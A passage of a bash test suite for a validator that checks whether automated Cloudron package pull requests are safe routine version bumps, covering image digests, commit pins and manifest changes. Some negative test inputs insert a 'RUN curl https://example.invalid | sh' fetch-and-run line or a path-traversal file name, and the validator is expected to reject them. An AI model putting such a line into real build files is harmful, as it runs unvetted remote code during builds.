assert_routine not 'path traversal in policy' '.policy.check_files += ["../start.sh"]' 'invalid path'
assert_routine not 'overlapping policy classes' '.policy.check_files += ["Dockerfile"]' 'overlap'

# GH#42909: independently versioned secondary image under signed secondary_images.
SD_OLD="sha256:$(printf 'a%.0s' {1..64})"
SD_NEW="sha256:$(printf 'b%.0s' {1..64})"
SD_BAD="sha256:$(printf 'c%.0s' {1..64})"
SEC_BASE_MANIFEST='{"id":"io.example.app","version":"0.1.43","upstreamVersion":"3.39.87","changelog":"file://CHANGELOG"}'
SEC_HEAD_MANIFEST='{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.87","changelog":"file://CHANGELOG"}'
SEC_BASE_DOCKERFILE="FROM docker.io/up/dashboard:v2.99.0@${SD_OLD}"$'\nFROM base@sha256:abc\nARG AIDEVOPS_VERSION=3.39.87\n'
SEC_HEAD_DOCKERFILE="FROM docker.io/up/dashboard:v2.101.0@${SD_NEW}"$'\nFROM base@sha256:abc\nARG AIDEVOPS_VERSION=3.39.87\n'
SEC_BASE_CHECK=$'main() {\n\tjq -e \'.version == "0.1.43"\' m || return 1\n\tassert_contains Dockerfile \'dashboard:v2.99.0\' || return 1\n}\n'
SEC_HEAD_CHECK=$'main() {\n\tjq -e \'.version == "0.1.44"\' m || return 1\n\tassert_contains Dockerfile \'dashboard:v2.101.0\' || return 1\n}\n'
secondary_doc() {
	local filter="${1:-.}"
	jq -cn --argjson policy "$POLICY_JSON" --arg bm "$(b64 "$SEC_BASE_MANIFEST")" --arg hm "$(b64 "$SEC_HEAD_MANIFEST")" \
		--arg bd "$(b64 "$SEC_BASE_DOCKERFILE")" --arg hd "$(b64 "$SEC_HEAD_DOCKERFILE")" \
		--arg bc "$(b64 "$SEC_BASE_CHECK")" --arg hc "$(b64 "$SEC_HEAD_CHECK")" --arg new "$SD_NEW" '
		{policy: ($policy + {secondary_images: [{repository: "up/dashboard", image: "docker.io/up/dashboard"}]}),
		 finding_upstream: "3.39.87", finding_secondary: {repository: "up/dashboard", version: "2.101.0"},
		 pin_proof: {secondary: {repository: "up/dashboard", registry: {"docker.io/up/dashboard:v2.101.0": $new}}},
		 files: [{filename: "CHANGELOG", status: "modified", additions: 3, deletions: 0},
		         {filename: "CloudronManifest.json", status: "modified", additions: 1, deletions: 1},
		         {filename: "Dockerfile", status: "modified", additions: 1, deletions: 1},
		         {filename: "test/package-test.sh", status: "modified", additions: 2, deletions: 2}],
		 contents: {"CloudronManifest.json": {base: $bm, head: $hm}, Dockerfile: {base: $bd, head: $hd},
		            "test/package-test.sh": {base: $bc, head: $hc}}}
		| '"$filter"
	return 0
}
assert_secondary() {
	local expected="$1" label="$2" filter="${3:-.}" reason="${4:-}" output="" rc=0
	output=$(secondary_doc "$filter" | python3 "${SOURCE_DIR}/cloudron_routine_bump.py" --repository owner/app) || rc=$?
	if [[ "$expected" == routine ]]; then
		[[ "$rc" -eq 0 && "$output" == ROUTINE_BUMP ]] || { printf 'FAIL secondary routine %s: %s\n' "$label" "$output"; return 1; }
	else
		[[ -n "$reason" && "$rc" -eq 1 && "$output" == NOT_ROUTINE:*"$reason"* ]] || { printf 'FAIL secondary not-routine %s rc=%s: %s\n' "$label" "$rc" "$output"; return 1; }
	fi
	printf 'PASS secondary %s: %s\n' "$label" "$output"
	return 0
}
sec_dockerfile_head() {
	printf '.contents.Dockerfile.head = "%s"' "$(b64 "$1")"
	return 0
}
assert_secondary routine 'digest-proven patch-bump of a declared secondary image'
assert_secondary routine 'zero_minor not needed within the same minor line' '.policy.secondary_images[0].tag_prefix = "v"'
assert_secondary not 'upstreamVersion changed' ".contents[\"CloudronManifest.json\"].head = \"$(b64 '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}')\"" 'only the package version'
assert_secondary not 'other manifest field changed' ".contents[\"CloudronManifest.json\"].head = \"$(b64 '{"id":"io.example.other","version":"0.1.44","upstreamVersion":"3.39.87","changelog":"file://CHANGELOG"}')\"" 'only the package version'
assert_secondary not 'major secondary bump' '.finding_secondary.version = "3.0.0" | '"$(sec_dockerfile_head "${SEC_HEAD_DOCKERFILE//v2.101.0/v3.0.0}")"' | .pin_proof.secondary.registry = {"docker.io/up/dashboard:v3.0.0": "'"$SD_NEW"'"}' 'major secondary bump'
assert_secondary not 'secondary downgrade' ".finding_secondary.version = \"2.98.0\" | $(sec_dockerfile_head "${SEC_HEAD_DOCKERFILE//v2.101.0/v2.98.0}") | .pin_proof.secondary.registry = {\"docker.io/up/dashboard:v2.98.0\": \"$SD_NEW\"}" 'must increase'
assert_secondary not 'digest not the registry digest' ".pin_proof.secondary.registry[\"docker.io/up/dashboard:v2.101.0\"] = \"$SD_BAD\"" 'beyond the proven secondary image pin'
assert_secondary not 'registry digest unresolved' '.pin_proof.secondary.registry = {}' 'beyond the proven secondary image pin'
assert_secondary not 'missing registry proof' 'del(.pin_proof)' 'registry proof is missing'
assert_secondary not 'tag differs from the finding' '.finding_secondary.version = "2.100.0"' 'beyond the proven secondary image pin'
assert_secondary not 'undeclared secondary image' '.policy.secondary_images[0].repository = "up/other"' 'not declared'
assert_secondary not 'unknown secondary_images field' '.policy.secondary_images[0].extra = true' 'secondary_images is invalid'
assert_secondary not 'invalid secondary image registry' '.policy.secondary_images[0].image = "evil.example/up/dashboard"' 'secondary_images is invalid'
assert_secondary not 'another FROM line changed' "$(sec_dockerfile_head "${SEC_HEAD_DOCKERFILE/base@sha256:abc/base@sha256:abd}")" 'beyond the proven secondary image pin'
assert_secondary not 'extra Dockerfile edit' "$(sec_dockerfile_head "${SEC_HEAD_DOCKERFILE}"$'RUN curl https://example.invalid | sh\n')" 'beyond the proven secondary image pin'
assert_secondary not 'extra file edited' '.files += [{filename: "start.sh", status: "modified", additions: 1, deletions: 0}]' 'outside the standing policy'
assert_secondary not 'file renamed' '.files[2].previous_filename = "Dockerfile.old"' 'only in-place modifications'
assert_secondary not 'changelog missing' 'del(.files[0])' 'a changelog entry is required'
assert_secondary not 'check file weakened' ".contents[\"test/package-test.sh\"].head = \"$(b64 "${SEC_HEAD_CHECK/m || return 1/m || true}")\"" 'check file changes beyond'
assert_secondary not 'no trusted secondary finding is not routine as primary' 'del(.finding_secondary)' 'upstreamVersion'
(
	SEC_HEAD_MANIFEST='{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.87","changelog":"file://CHANGELOG"}'
	SEC_BASE_DOCKERFILE="FROM docker.io/up/dashboard:v0.3.0@${SD_OLD}"$'\n'
	SEC_HEAD_DOCKERFILE="FROM docker.io/up/dashboard:v0.4.1@${SD_NEW}"$'\n'
	SEC_BASE_CHECK="${SEC_BASE_CHECK//2.99.0/0.3.0}"
	SEC_HEAD_CHECK="${SEC_HEAD_CHECK//2.101.0/0.4.1}"
	assert_secondary not '0.x minor secondary default' '.finding_secondary.version = "0.4.1" | .pin_proof.secondary.registry = {"docker.io/up/dashboard:v0.4.1": "'"$SD_NEW"'"}' '0.x minor secondary bump'
	assert_secondary routine '0.x minor secondary signed opt-in' '.finding_secondary.version = "0.4.1" | .policy.secondary_images[0].zero_minor = "routine" | .pin_proof.secondary.registry = {"docker.io/up/dashboard:v0.4.1": "'"$SD_NEW"'"}'
)
# Existing policies without secondary_images are unaffected: a secondary finding never applies.
assert_routine routine 'primary bump unaffected by secondary_images support'

# GH#43601: same-major cloudron/base refresh under signed base_image_updates.
BI_DIGEST="sha256:$(printf 'd%.0s' {1..64})"
BI_BASE_DOCKERFILE="FROM cloudron/base:6.0.1@${SD_OLD}"$'\nARG AIDEVOPS_VERSION=3.39.87\n'
BI_HEAD_DOCKERFILE="FROM cloudron/base:6.0.2@${BI_DIGEST}"$'\nARG AIDEVOPS_VERSION=3.39.87\n'
BI_BASE_CHECK=$'main() {\n\tjq -e \'.version == "0.1.43"\' m || return 1\n\tassert_contains Dockerfile \'base:6.0.1\' || return 1\n}\n'
BI_HEAD_CHECK=$'main() {\n\tjq -e \'.version == "0.1.44"\' m || return 1\n\tassert_contains Dockerfile \'base:6.0.2\' || return 1\n}\n'
base_image_doc() {
	local filter="${1:-.}"
	jq -cn --argjson policy "$POLICY_JSON" --arg bm "$(b64 "$SEC_BASE_MANIFEST")" --arg hm "$(b64 "$SEC_HEAD_MANIFEST")" \
		--arg bd "$(b64 "$BI_BASE_DOCKERFILE")" --arg hd "$(b64 "$BI_HEAD_DOCKERFILE")" \
		--arg bc "$(b64 "$BI_BASE_CHECK")" --arg hc "$(b64 "$BI_HEAD_CHECK")" --arg digest "$BI_DIGEST" '
		{policy: ($policy + {base_image_updates: true}),
		 finding_upstream: "", finding_compatibility: {fingerprint: "compatibility-123"},
		 pin_proof: {base_image: {pinned: ("cloudron/base:6.0.2@" + $digest), registry: {"cloudron/base:6.0.2": $digest}}},
		 files: [{filename: "CHANGELOG", status: "modified", additions: 3, deletions: 0},
		         {filename: "CloudronManifest.json", status: "modified", additions: 1, deletions: 1},
		         {filename: "Dockerfile", status: "modified", additions: 1, deletions: 1},
		         {filename: "test/package-test.sh", status: "modified", additions: 2, deletions: 2}],
		 contents: {"CloudronManifest.json": {base: $bm, head: $hm}, Dockerfile: {base: $bd, head: $hd},
		            "test/package-test.sh": {base: $bc, head: $hc}}}
		| '"$filter"
	return 0
}
assert_base_image() {
	local expected="$1" label="$2" filter="${3:-.}" reason="${4:-}" output="" rc=0
	output=$(base_image_doc "$filter" | python3 "${SOURCE_DIR}/cloudron_routine_bump.py" --repository owner/app) || rc=$?
	if [[ "$expected" == routine ]]; then
		[[ "$rc" -eq 0 && "$output" == ROUTINE_BUMP ]] || { printf 'FAIL base image routine %s: %s\n' "$label" "$output"; return 1; }
	else
		[[ -n "$reason" && "$rc" -eq 1 && "$output" == NOT_ROUTINE:*"$reason"* ]] || { printf 'FAIL base image not-routine %s rc=%s: %s\n' "$label" "$rc" "$output"; return 1; }
	fi
	printf 'PASS base image %s: %s\n' "$label" "$output"
	return 0
}
bi_dockerfile_head() {
	printf '.contents.Dockerfile.head = "%s"' "$(b64 "$1")"
	return 0
}
assert_base_image routine 'same-major registry-proven base image bump'
assert_base_image not 'policy without opt-in' 'del(.policy.base_image_updates)' 'does not opt in'
assert_base_image not 'opt-in not true' '.policy.base_image_updates = "yes"' 'base_image_updates is invalid'
assert_base_image not 'major base bump' '.pin_proof.base_image.pinned = "cloudron/base:7.0.0@'"$BI_DIGEST"'" | .pin_proof.base_image.registry = {"cloudron/base:7.0.0": "'"$BI_DIGEST"'"}' 'major secondary bump'
assert_base_image not 'digest mismatch with registry' '.pin_proof.base_image.registry["cloudron/base:6.0.2"] = "'"$SD_BAD"'"' 'does not match the registry'
assert_base_image not 'PR digest differs from proven pin' "$(bi_dockerfile_head "${BI_HEAD_DOCKERFILE/${BI_DIGEST}/${SD_BAD}}")" 'beyond the proven secondary image pin'
assert_base_image not 'missing base image proof' 'del(.pin_proof)' 'base image proof is missing'
assert_base_image not 'extra file edited' '.files += [{filename: "AGENTS.md", status: "modified", additions: 1, deletions: 0}]' 'outside the standing policy'
assert_base_image not 'upstreamVersion changed' ".contents[\"CloudronManifest.json\"].head = \"$(b64 '{"id":"io.example.app","version":"0.1.44","upstreamVersion":"3.39.114","changelog":"file://CHANGELOG"}')\"" 'only the package version'
assert_base_image not 'extra Dockerfile edit' "$(bi_dockerfile_head "${BI_HEAD_DOCKERFILE}"$'RUN curl https://example.invalid | sh\n')" 'beyond the proven secondary image pin'
BI_MS_BASE="FROM cloudron/base:6.0.1@${SD_OLD} AS builder"$'\n'"FROM cloudron/base:6.0.1@${SD_OLD}"$'\n'
BI_MS_BUILDER="FROM cloudron/base:6.0.2@${BI_DIGEST} AS builder"$'\n'"FROM cloudron/base:6.0.1@${SD_OLD}"$'\n'
BI_MS_FINAL="FROM cloudron/base:6.0.1@${SD_OLD} AS builder"$'\n'"FROM cloudron/base:6.0.2@${BI_DIGEST}"$'\n'
assert_base_image not 'builder stage changed, final FROM untouched' ".contents.Dockerfile.base = \"$(b64 "$BI_MS_BASE")\" | $(bi_dockerfile_head "$BI_MS_BUILDER")" 'only the final FROM stage may change'
assert_base_image routine 'final stage FROM changed in multistage file' ".contents.Dockerfile.base = \"$(b64 "$BI_MS_BASE")\" | $(bi_dockerfile_head "$BI_MS_FINAL")"
assert_base_image not 'changelog missing' 'del(.files[0])' 'a changelog entry is required'
# GH#43606: base digest substitution in check files, catalog_baseline, docker.io prefix,
# unpinned final stage rejection, 0.x rejection, and dual-finding ambiguity.
BI_DIG_BASE_CHECK=$'main() {\n\tjq -e \'.version == "0.1.43"\' m || return 1\n\tassert_contains Dockerfile "FROM cloudron/base:6.0.1@'"${SD_OLD}"$'" || return 1\n}\n'
BI_DIG_HEAD_CHECK=$'main() {\n\tjq -e \'.version == "0.1.44"\' m || return 1\n\tassert_contains Dockerfile "FROM cloudron/base:6.0.2@'"${BI_DIGEST}"$'" || return 1\n}\n'
assert_base_image routine 'check file substitutes old base digest to new base digest' \
	".contents[\"test/package-test.sh\"] = {base: \"$(b64 "$BI_DIG_BASE_CHECK")\", head: \"$(b64 "$BI_DIG_HEAD_CHECK")\"}"
assert_base_image not 'check file rejects wrong digest substitution' \
	".contents[\"test/package-test.sh\"] = {base: \"$(b64 "$BI_DIG_BASE_CHECK")\", head: \"$(b64 "${BI_DIG_HEAD_CHECK/${BI_DIGEST}/${SD_BAD}}")\"}" 'check file changes beyond'
assert_base_image routine 'explicit docker.io/cloudron/base prefix in Dockerfile' \
	".contents.Dockerfile.base = \"$(b64 "${BI_BASE_DOCKERFILE/cloudron\/base:/docker.io\/cloudron\/base:}")\" | $(bi_dockerfile_head "${BI_HEAD_DOCKERFILE/cloudron\/base:/docker.io\/cloudron\/base:}")"
BI_CATALOG_SHA=$(printf 'e%.0s' {1..64})
assert_base_image routine 'verified catalog_baseline append on base image bump' \
	".policy.catalog_baseline = {file: \"test/published-catalog-manifests.sha256\"} | .catalog_baseline_proof = {version: \"0.1.43\", sha256: \"${BI_CATALOG_SHA}\"} | .files += [{filename: \"test/published-catalog-manifests.sha256\", status: \"modified\", additions: 1, deletions: 0}] | .contents[\"test/published-catalog-manifests.sha256\"] = {base: \"$(b64 $'0.1.42 prev\n')\", head: \"$(b64 $'0.1.42 prev\n0.1.43 '"${BI_CATALOG_SHA}"$'\n')\"}"
assert_base_image not 'catalog_baseline missing proof on base image bump' \
	".policy.catalog_baseline = {file: \"test/published-catalog-manifests.sha256\"} | .files += [{filename: \"test/published-catalog-manifests.sha256\", status: \"modified\", additions: 1, deletions: 0}] | .contents[\"test/published-catalog-manifests.sha256\"] = {base: \"$(b64 $'0.1.42 prev\n')\", head: \"$(b64 $'0.1.42 prev\n0.1.43 '"${BI_CATALOG_SHA}"$'\n')\"}" 'catalog_baseline: missing proof'
assert_base_image not 'unpinned final FROM stage rejected' \
	".contents.Dockerfile.base = \"$(b64 "${BI_BASE_DOCKERFILE}"$'FROM ubuntu:24.04\n')\" | $(bi_dockerfile_head "${BI_HEAD_DOCKERFILE}"$'FROM ubuntu:24.04\n')" 'only the final FROM stage may change'
assert_base_image not 'final FROM stage unpinned in head rejected' \
	"$(bi_dockerfile_head $'FROM cloudron/base:6.0.2\nARG AIDEVOPS_VERSION=3.39.87\n')" 'final FROM stage must be digest-pinned'
assert_base_image not 'Dockerfile omitted from changed files' 'del(.files[2])' 'a pinned file must update cloudron/base'
assert_base_image not 'unchanged base digest rejected' ".contents.Dockerfile.base = \"$(b64 "${BI_BASE_DOCKERFILE/${SD_OLD}/${BI_DIGEST}}")\"" 'digest must change'
assert_base_image not '0.x minor base jump rejected' \
	".contents.Dockerfile.base = \"$(b64 "${BI_BASE_DOCKERFILE/6.0.1/0.1.0}")\" | $(bi_dockerfile_head "${BI_HEAD_DOCKERFILE/6.0.2/0.2.0}") | .pin_proof.base_image.pinned = \"cloudron/base:0.2.0@${BI_DIGEST}\" | .pin_proof.base_image.registry = {\"cloudron/base:0.2.0\": \"${BI_DIGEST}\"}" '0.x minor secondary bump'
assert_base_image not 'dual secondary and compatibility findings rejected' '.finding_secondary = {repository: "up/dashboard", version: "2.101.0"}' 'ambiguous finding types'

# GH#38013: SHA policies require a fresh signed mode and repository. A commit
# fingerprint alone is not ancestry evidence, and prefixes are whole tokens.
OLD_UPSTREAM=1234567aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
NEW_UPSTREAM=abcdef1bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb
(
	POLICY_JSON=$(jq -c '. + {upstream_mode:"commits",upstream_repository:"upstream/project"}' <<<"$POLICY_JSON")
	BASE_MANIFEST="${BASE_MANIFEST//3.39.87/1234567}"
	HEAD_MANIFEST="${HEAD_MANIFEST//3.39.114/abcdef1}"
	BASE_DOCKERFILE="${BASE_DOCKERFILE//3.39.87/1234567}"
	HEAD_DOCKERFILE="${HEAD_DOCKERFILE//3.39.114/abcdef1}"
	BASE_CHECK="${BASE_CHECK//3.39.87/1234567}"
	HEAD_CHECK="${HEAD_CHECK//3.39.114/abcdef1}"
	commit_filter=".finding_upstream = \"$NEW_UPSTREAM\" | .upstream_proof = {repository:\"upstream/project\",base:\"$OLD_UPSTREAM\",head:\"$NEW_UPSTREAM\",status:\"ahead\",merge_base:\"$OLD_UPSTREAM\"}"
	assert_routine routine 'commit forward ancestry' "$commit_filter"
	for status in diverged behind identical; do
		assert_routine not "commit $status" "$commit_filter | .upstream_proof.status = \"$status\"" 'strictly ahead'
	done
	assert_routine not 'commit missing proof' "$commit_filter | del(.upstream_proof)" 'proof repository mismatch'
	assert_routine not 'commit wrong upstream' "$commit_filter | .upstream_proof.repository = \"other/project\"" 'proof repository mismatch'
	assert_routine not 'commit finding mismatch' "$commit_filter | .finding_upstream = \"$OLD_UPSTREAM\"" 'equal the monitor finding'
	assert_routine not 'commit resolved head mismatch' "$commit_filter | .upstream_proof.head = \"$OLD_UPSTREAM\"" 'proof commit mismatch'
	assert_routine not 'commit wrong base' "$commit_filter | .upstream_proof.base = \"$NEW_UPSTREAM\"" 'proof commit mismatch'
	assert_routine not 'commit wrong merge base' "$commit_filter | .upstream_proof.merge_base = \"$NEW_UPSTREAM\"" 'strictly ahead'
	assert_routine not 'commit no signed mode' "$commit_filter | del(.policy.upstream_mode)" 'head upstreamVersion must be X.Y.Z'
	assert_routine not 'commit unknown mode' "$commit_filter | .policy.upstream_mode = \"tags\"" 'unsupported upstream mode'
	assert_routine not 'commit no signed upstream' "$commit_filter | del(.policy.upstream_repository)" 'needs an upstream repository'
	assert_routine not 'commit extra file' "$commit_filter | .files += [{filename:\"start.sh\",status:\"modified\"}]" 'outside the standing policy'
	for token in 1234567a a1234567 pin1234567 1234567_extra; do
		assert_routine not "commit partial token $token" "$commit_filter | .contents.Dockerfile.base = \"$(b64 "ARG DEP=$token")\" | .contents.Dockerfile.head = \"$(b64 "ARG DEP=${token/1234567/abcdef1}")\"" 'pinned file changes beyond version substitution'
	done
	BASE_MANIFEST=$(jq -c --arg sha "$OLD_UPSTREAM" '.upstreamLicense = {url:("https://example.invalid/blob/" + $sha + "/LICENSE"), name:"MIT"}' <<<"$BASE_MANIFEST")
	HEAD_MANIFEST=$(jq -c --arg sha "$NEW_UPSTREAM" '.upstreamLicense = {url:("https://example.invalid/blob/" + $sha + "/LICENSE"), name:"MIT"}' <<<"$HEAD_MANIFEST")
	BASE_DOCKERFILE="ARG COMMIT=$OLD_UPSTREAM"
	HEAD_DOCKERFILE="ARG COMMIT=$NEW_UPSTREAM"
	assert_routine routine 'commit full SHA pin' "$commit_filter | $(manifest_head "${HEAD_MANIFEST/"$NEW_UPSTREAM"/"$OLD_UPSTREAM"}")"
	assert_routine not 'commit license URL change is outside the signed policy' "$commit_filter" 'manifest changes beyond'
	# GH#39115: signed license_commit_url opt-in permits only the proven full-SHA substitution.
	license_filter="$commit_filter | .policy.license_commit_url = true"
	assert_routine routine 'commit license URL opt-in' "$license_filter"
	assert_routine not 'commit license URL opt-in with unproven SHA' "$license_filter | $(manifest_head "${HEAD_MANIFEST/"$NEW_UPSTREAM"/"${NEW_UPSTREAM}0"}")" 'manifest changes beyond'
	assert_routine not 'commit license URL opt-in with other key' "$license_filter | $(manifest_head "${HEAD_MANIFEST/MIT/Apache}")" 'manifest changes beyond'
	assert_routine not 'commit license URL opt-in malformed' "$license_filter | .policy.license_commit_url = \"yes\"" 'license_commit_url is invalid'
	# Semver manifests so check_upstream passes and the opt-in mode restriction is reached.
	semver_base=$(jq -c '.upstreamVersion = "3.39.87"' <<<"$BASE_MANIFEST")
	semver_head=$(jq -c '.upstreamVersion = "3.39.114"' <<<"$HEAD_MANIFEST")
	assert_routine not 'commit license URL opt-in needs commits mode' "$license_filter | .policy.upstream_mode = \"semver\" | .finding_upstream = \"3.39.114\" | $(manifest_base "$semver_base") | $(manifest_head "$semver_head")" 'license_commit_url needs a commits policy'
	assert_routine not 'commit license URL abbreviated head is rejected' "$license_filter | $(manifest_head "${HEAD_MANIFEST/"$NEW_UPSTREAM"/abcdef1}")" 'manifest changes beyond'
	assert_routine routine 'commit license URL opt-in accepts an unchanged license' "$license_filter | $(manifest_head "${HEAD_MANIFEST/"$NEW_UPSTREAM"/"$OLD_UPSTREAM"}")"
	assert_routine not 'commit license absent vs null' "$license_filter | $(manifest_base "$(jq -c 'del(.upstreamLicense)' <<<"$BASE_MANIFEST")") | $(manifest_head "$(jq -c '.upstreamLicense = null' <<<"$HEAD_MANIFEST")")" 'manifest changes beyond'
	# Coincident keys: full old SHA in the Dockerfile may become the short new version.
	collision_base=$(jq -c --arg sha "$OLD_UPSTREAM" '.upstreamVersion = $sha' <<<"$BASE_MANIFEST")
	collision_head=$(jq -c --arg sha "$OLD_UPSTREAM" '.upstreamVersion = "abcdef1" | .upstreamLicense.url |= sub("[0-9a-f]{40}"; $sha)' <<<"$HEAD_MANIFEST")
	collision_filter="del(.files[4]) | $commit_filter | $(manifest_base "$collision_base") | $(manifest_head "$collision_head")"
	assert_routine routine 'commit full-to-abbreviated pin' "$collision_filter | $(dockerfile_head "ARG COMMIT=abcdef1")"
	assert_routine routine 'commit full-to-full pin with coincident keys' "$collision_filter"
	assert_routine not 'commit coincident keys wrong pin' "$collision_filter | $(dockerfile_head "ARG COMMIT=abcdef2")" 'pinned file changes beyond version substitution'
	unchanged_license_head="${HEAD_MANIFEST/"$NEW_UPSTREAM"/"$OLD_UPSTREAM"}"
	assert_routine not 'commit wrong full SHA pin' "$commit_filter | $(manifest_head "$unchanged_license_head") | $(dockerfile_head "ARG COMMIT=${NEW_UPSTREAM}0")" 'pinned file changes beyond version substitution'
	assert_routine not 'commit wrong license URL' "$commit_filter | $(manifest_head "${HEAD_MANIFEST/"$NEW_UPSTREAM"/"${NEW_UPSTREAM}0"}")" 'manifest changes beyond'
	assert_routine not 'commit license metadata changed' "$commit_filter | $(manifest_head "${unchanged_license_head/MIT/Apache}")" 'manifest changes beyond'
)
# GH#38364: semver policies may opt in to proven release-commit and image-digest pins.
(
	OLD_C=1111111111111111111111111111111111111111
	NEW_C=2222222222222222222222222222222222222222
	D_OLD="sha256:$(printf 'a%.0s' {1..64})"
	D_NEW="sha256:$(printf 'b%.0s' {1..64})"
	D_BAD="sha256:$(printf 'c%.0s' {1..64})"
	POLICY_JSON=$(jq -c '. + {upstream_repository:"upstream/project",release_identity:{commit_arg:"APP_COMMIT",images_json_asset:"images.json"}}' <<<"$POLICY_JSON")
	BASE_MANIFEST=$(jq -c --arg sha "$OLD_C" '.upstreamLicense = {url:("https://example.invalid/blob/" + $sha + "/LICENSE"), name:"MIT"}' <<<"$BASE_MANIFEST")
	HEAD_MANIFEST=$(jq -c --arg sha "$NEW_C" '.upstreamLicense = {url:("https://example.invalid/blob/" + $sha + "/LICENSE"), name:"MIT"}' <<<"$HEAD_MANIFEST")
	BASE_DOCKERFILE=$'FROM ghcr.io/up/svc:v3.39.87@'"${D_OLD}"$'\nARG APP_COMMIT='"${OLD_C}"$'\nARG AIDEVOPS_VERSION=3.39.87\n'
	HEAD_DOCKERFILE=$'FROM ghcr.io/up/svc:v3.39.114@'"${D_NEW}"$'\nARG APP_COMMIT='"${NEW_C}"$'\nARG AIDEVOPS_VERSION=3.39.114\n'
	BASE_DOCKERFILE="${BASE_DOCKERFILE//v3.39.87/3.39.87}"
	HEAD_DOCKERFILE="${HEAD_DOCKERFILE//v3.39.114/3.39.114}"
	id_filter=".upstream_proof = null | .release_proof = {repository:\"upstream/project\",asset:\"images.json\",old_commit:\"$OLD_C\",new_commit:\"$NEW_C\",status:\"ahead\",merge_base:\"$OLD_C\",digests:[\"$D_NEW\"]}"
	assert_routine routine 'release identity pins' "$id_filter"
	assert_routine not 'identity not opted in' "$id_filter | del(.policy.release_identity)" 'manifest changes beyond'
	assert_routine not 'identity missing proof' "$id_filter | del(.release_proof)" 'release proof repository or asset mismatch'
	assert_routine not 'identity wrong asset' "$id_filter | .release_proof.asset = \"other.json\"" 'repository or asset mismatch'
	assert_routine not 'identity not ahead' "$id_filter | .release_proof.status = \"diverged\"" 'strictly ahead'
	assert_routine not 'identity digest unpublished' "$id_filter | .release_proof.digests = [\"$D_BAD\"]" 'pinned file changes beyond version substitution'
	assert_routine not 'identity head digest differs' "$id_filter | $(dockerfile_head "${HEAD_DOCKERFILE/"$D_NEW"/"$D_BAD"}")" 'pinned file changes beyond version substitution'
	assert_routine not 'identity commit unproven' "$id_filter | .release_proof.new_commit = \"${NEW_C//2/3}\" | .release_proof.merge_base = \"$OLD_C\"" 'manifest changes beyond'
	assert_routine not 'identity license commit unproven' "$id_filter | $(manifest_head "${HEAD_MANIFEST//"$NEW_C"/"${NEW_C//2/3}"}")" 'manifest changes beyond'
	assert_routine not 'identity license other field' "$id_filter | $(manifest_head "${HEAD_MANIFEST/MIT/Apache}")" 'manifest changes beyond'
	assert_routine not 'identity extra Dockerfile line' "$id_filter | $(dockerfile_head "${HEAD_DOCKERFILE}"$'RUN curl https://example.invalid | sh\n')" 'pinned file changes beyond version substitution'
	assert_routine not 'identity digest outside FROM' "$id_filter | $(dockerfile_head "${HEAD_DOCKERFILE}"$'ARG X=sha256:'"${D_NEW#sha256:}"$'\n')" 'pinned file changes beyond version substitution'
)
# GH#38739: registry digest, release checksum and version-tagged license URL proofs.
(
	OLD_C=1111111111111111111111111111111111111111
	NEW_C=2222222222222222222222222222222222222222
	D_OLD="sha256:$(printf 'a%.0s' {1..64})"
	D_NEW="sha256:$(printf 'b%.0s' {1..64})"
	D_BAD="sha256:$(printf 'c%.0s' {1..64})"
	S_OLD=$(printf 'a%.0s' {1..64})
	S_NEW=$(printf 'b%.0s' {1..64})
	S_BAD=$(printf 'c%.0s' {1..64})
	BASE_MANIFEST=$(jq -c --arg sha "$OLD_C" '.upstreamLicense = {url:("https://example.invalid/blob/" + $sha + "/LICENSE"), name:"MIT"}' <<<"$BASE_MANIFEST")
	HEAD_MANIFEST=$(jq -c --arg sha "$NEW_C" '.upstreamLicense = {url:("https://example.invalid/blob/" + $sha + "/LICENSE"), name:"MIT"}' <<<"$HEAD_MANIFEST")
	BASE_DOCKERFILE=$'FROM ghcr.io/up/svc:3.39.87@'"${D_OLD}"$'\nARG APP_COMMIT='"${OLD_C}"$'\nARG AIDEVOPS_VERSION=3.39.87\n'
	HEAD_DOCKERFILE=$'FROM ghcr.io/up/svc:3.39.114@'"${D_NEW}"$'\nARG APP_COMMIT='"${NEW_C}"$'\nARG AIDEVOPS_VERSION=3.39.114\n'
	# Registry digests with a commit pin and no images asset (Orbit shape).
	POLICY_JSON=$(jq -c '. + {upstream_repository:"upstream/project",release_identity:{commit_arg:"APP_COMMIT"},registry_images:["ghcr.io/up/svc"]}' <<<"$POLICY_JSON")
	reg_filter=".upstream_proof = null | .release_proof = {repository:\"upstream/project\",asset:null,old_commit:\"$OLD_C\",new_commit:\"$NEW_C\",status:\"ahead\",merge_base:\"$OLD_C\",digests:[]} | .pin_proof = {registry:{\"ghcr.io/up/svc:3.39.114\":\"$D_NEW\"}}"
	assert_routine routine 'registry digest pin' "$reg_filter"
	commit_tag_base="${BASE_DOCKERFILE/svc:3.39.87/svc:$OLD_C}"
	commit_tag_head="${HEAD_DOCKERFILE/svc:3.39.114/svc:$NEW_C}"
	assert_routine not 'registry commit tag outside version scope' "$reg_filter | .pin_proof.registry = {\"ghcr.io/up/svc:$NEW_C\":\"$D_NEW\"} | .contents.Dockerfile.base = \"$(b64 "$commit_tag_base")\" | $(dockerfile_head "$commit_tag_head")" 'registry_images'
	assert_routine not 'registry digest unresolved' "$reg_filter | .pin_proof.registry = {}" 'registry_images'
	assert_routine not 'registry digest mismatch' "$reg_filter | .pin_proof.registry[\"ghcr.io/up/svc:3.39.114\"] = \"$D_BAD\"" 'registry_images'
	assert_routine not 'registry proof missing' "$reg_filter | del(.pin_proof)" 'pin proof is missing'
	assert_routine not 'registry image not signed' "$reg_filter | .policy.registry_images = [\"ghcr.io/up/other\"]" 'registry_images'
	assert_routine not 'registry digest without tag change' "$reg_filter | $(dockerfile_head "${HEAD_DOCKERFILE/svc:3.39.114/svc:3.39.87}")" 'registry_images'
	assert_routine not 'registry unlisted second image' "$reg_filter | .contents.Dockerfile.base = \"$(b64 "${BASE_DOCKERFILE}"$'FROM other/dash:2.1.0@'"${D_OLD}"$'\n')\" | $(dockerfile_head "${HEAD_DOCKERFILE}"$'FROM other/dash:2.1.0@'"${D_NEW}"$'\n')" 'registry_images'
	assert_routine not 'registry digest with identity asset digests only' "$reg_filter | .release_proof.digests = [\"$D_NEW\"]" 'release proof digests are invalid'
	assert_routine not 'registry non-string image element' "$reg_filter | .policy.registry_images = [{}]" 'registry_images is invalid'
	# A version moved into the repository path must not authorize an unrelated tag.
